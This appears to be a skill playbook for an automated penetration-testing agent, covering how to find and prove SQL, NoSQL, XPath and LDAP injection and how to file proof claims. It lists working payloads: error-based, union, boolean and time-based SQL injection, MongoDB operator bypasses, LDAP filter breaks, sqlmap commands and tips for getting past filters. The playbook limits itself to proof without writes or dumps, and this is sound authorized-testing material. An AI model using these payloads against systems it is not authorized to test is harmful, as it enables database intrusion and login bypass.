---
name: playbook-query-injection
description: Test for injection into a query language - SQL (error, union, boolean, time), NoSQL operators, XPath and LDAP filters - and prove it with a computed_marker, boolean_differential or timing_differential claim. Use when a parameter filters, sorts, looks up or authenticates against a data store.
---

# Query injection

Claim classes: `sqli`, `nosqli`, `xpath_injection`, `ldap_injection`. The work is done when the data store evaluated a condition or an expression you wrote and the claim at the end of this playbook is filed.

## Where to look

- Every value that selects, filters, sorts or pages: IDs, search terms, `sort` and `order` (a column name cannot be bound as a parameter, so it is often concatenated), `limit` and `offset`, date ranges, JSON bodies, GraphQL arguments.
- Values the application stores and uses later: `User-Agent`, `Referer`, `X-Forwarded-For`, cookie values, names that reappear in a report (second-order injection).
- Login and password-reset forms, and any lookup by e-mail or user name.
- NoSQL: JSON bodies, and form parameters that accept brackets (`user[$ne]=`). LDAP: logins and directory searches backed by a directory. XPath: logins and searches backed by an XML file.

## Method

1. **Break the syntax.** After a baseline, send `'`, `"`, `\`, `)` and `;` one at a time. Note every change: an error that names the engine (MySQL, PostgreSQL, SQL Server, Oracle, SQLite), a different status, a different length, an empty result.
2. **Find the context.** Numeric: `id=10` against `id=11-1`. String: `x'||'y` or `x' 'y` against `xy`. Identifier: `sort=name` against `sort=(select 1)`. The same answer for both forms of a pair means the store computed your expression.
3. **Visible result.** Where an error is shown, put a product into it:
   - MySQL: `extractvalue(1,concat(0x7e,1337*7331))`
   - PostgreSQL: `cast((select 1337*7331)::text||'x' as int)`
   - SQL Server: `convert(int,concat('x',1337*7331))`
   Where rows are shown, find the column count with `ORDER BY n`, then `UNION SELECT` with the product in a column that is printed.
4. **Boolean.** No visible result: compare a true condition with a false one, `AND 482913=482913` against `AND 482913=917204`. Two stable, different answers are the signal. Use numbers, not `1=1`, which filters know.
5. **Time.** No difference at all: a delay that follows your number. `SLEEP(3)` (MySQL), `pg_sleep(3)` (PostgreSQL), `WAITFOR DELAY '0:0:3'` (SQL Server), `dbms_pipe.receive_message('a',3)` (Oracle). Check that 0, 3 and 6 seconds give three different latencies before you rely on it.
6. **sqlmap**, to confirm a parameter you already suspect or to find the technique: `sqlmap -u URL -p PARAM --batch --level 2 --risk 1`. Stay at `--risk 1`: higher levels add OR-based payloads that can change rows in an UPDATE or DELETE. For impact read `--banner --current-user --current-db`; do not dump tables and do not ask for a shell unless the task's constraints say so. What sqlmap reports is a lead: take its payload, send it once yourself with unusual numbers, and build the claim from that request.
7. **NoSQL (MongoDB).** Operators in place of a value: `{"password":{"$ne":null}}`, `password[$ne]=x`, `{"$regex":"^a"}` to read a value letter by letter, `$where` with script where it is enabled. A condition you can state with numbers: `{"$expr":{"$eq":[482913,482913]}}`.
8. **XPath.** `' or 482913=482913 or 'a'='b` against the same with `482913=917204`.
9. **LDAP.** `*`, `)(`, `*)(uid=*))(|(uid=*`. A filter cannot compare two literals, so a true and a false form written with numbers rarely exist; see Proof.
10. **Stop at proof.** Read the version and the current user. No INSERT, UPDATE or DELETE, no stacked writes, no file writes and no command execution through the database unless the task's constraints allow them.

## What is not this bug

- A 500 on a quote with no other difference is a lead. It becomes a finding when the store evaluates something.
- A page that repeats your input, numbers included, has not computed anything.
- A web application firewall that blocks `AND 1=1` has answered for itself. Change the form of the condition and look for what passes.

## Proof

Send the request that shows the behaviour from the shell, so the recording proxy stores it. Find it with traffic_search, read it with traffic_get and pass its ID as `proof_traffic_id`.

A product in the response (error or union):

```json
{
  "class": "sqli",
  "oracle": "computed_marker",
  "proof_traffic_id": "ID_FROM_TRAFFIC_SEARCH",
  "inject": {
    "find": "extractvalue(1,concat(0x7e,1337*7331))",
    "template": "extractvalue(1,concat(0x7e,${A}*${B}))"
  }
}
```

A true and a false condition:

```json
{
  "class": "sqli",
  "oracle": "boolean_differential",
  "proof_traffic_id": "ID_FROM_TRAFFIC_SEARCH",
  "inject": {"find": "%27+AND+482913%3D482913--+-"},
  "true_template": "%27+AND+${N}%3D${N}--+-",
  "false_template": "%27+AND+${N}%3D${M}--+-"
}
```

A delay that follows the number:

```json
{
  "class": "sqli",
  "oracle": "timing_differential",
  "proof_traffic_id": "ID_FROM_TRAFFIC_SEARCH",
  "inject": {
    "find": "%27%3BSELECT+pg_sleep%283%29--",
    "template": "%27%3BSELECT+pg_sleep%28${DELAY}%29--"
  }
}
```

The same shapes serve the other classes, for example `nosqli` with `"true_template": "{\"$expr\":{\"$eq\":[${N},${N}]}}"`.

- `inject.find` is the payload as it went on the wire and occurs once in the request. It can be the part that changes; it need not be the whole parameter.
- `boolean_differential` takes no `inject.template`. The true template uses `${N}` at least twice, and the false template is the true one with `${M}` in place of the second `${N}`. The server sends several of each with fresh numbers and removes every echo of the payload before it compares, so a page that repeats input cannot pass. A true form answered with a 4xx or 5xx is unverifiable: that is what a filter for tautologies looks like, so write the condition another way.
- `timing_differential` renders `${DELAY}` as 0, 3 and 6. A fixed delay or a heavy query that does not scale with the number will not pass; use the boolean form there.
- An operator injection without a condition you can write with numbers (`$ne`, most LDAP filters) has no claim. Report it without one: give the traffic IDs of the baseline and of the bypass as traffic_refs.
- `replay_safe` is required for a request that is not GET, HEAD or OPTIONS. Set it only when sending the request a few more times does no damage.

When the result is refuted or unverifiable, read `proof.reason`, correct the claim and send it with submit_proof. Do not report the finding a second time.
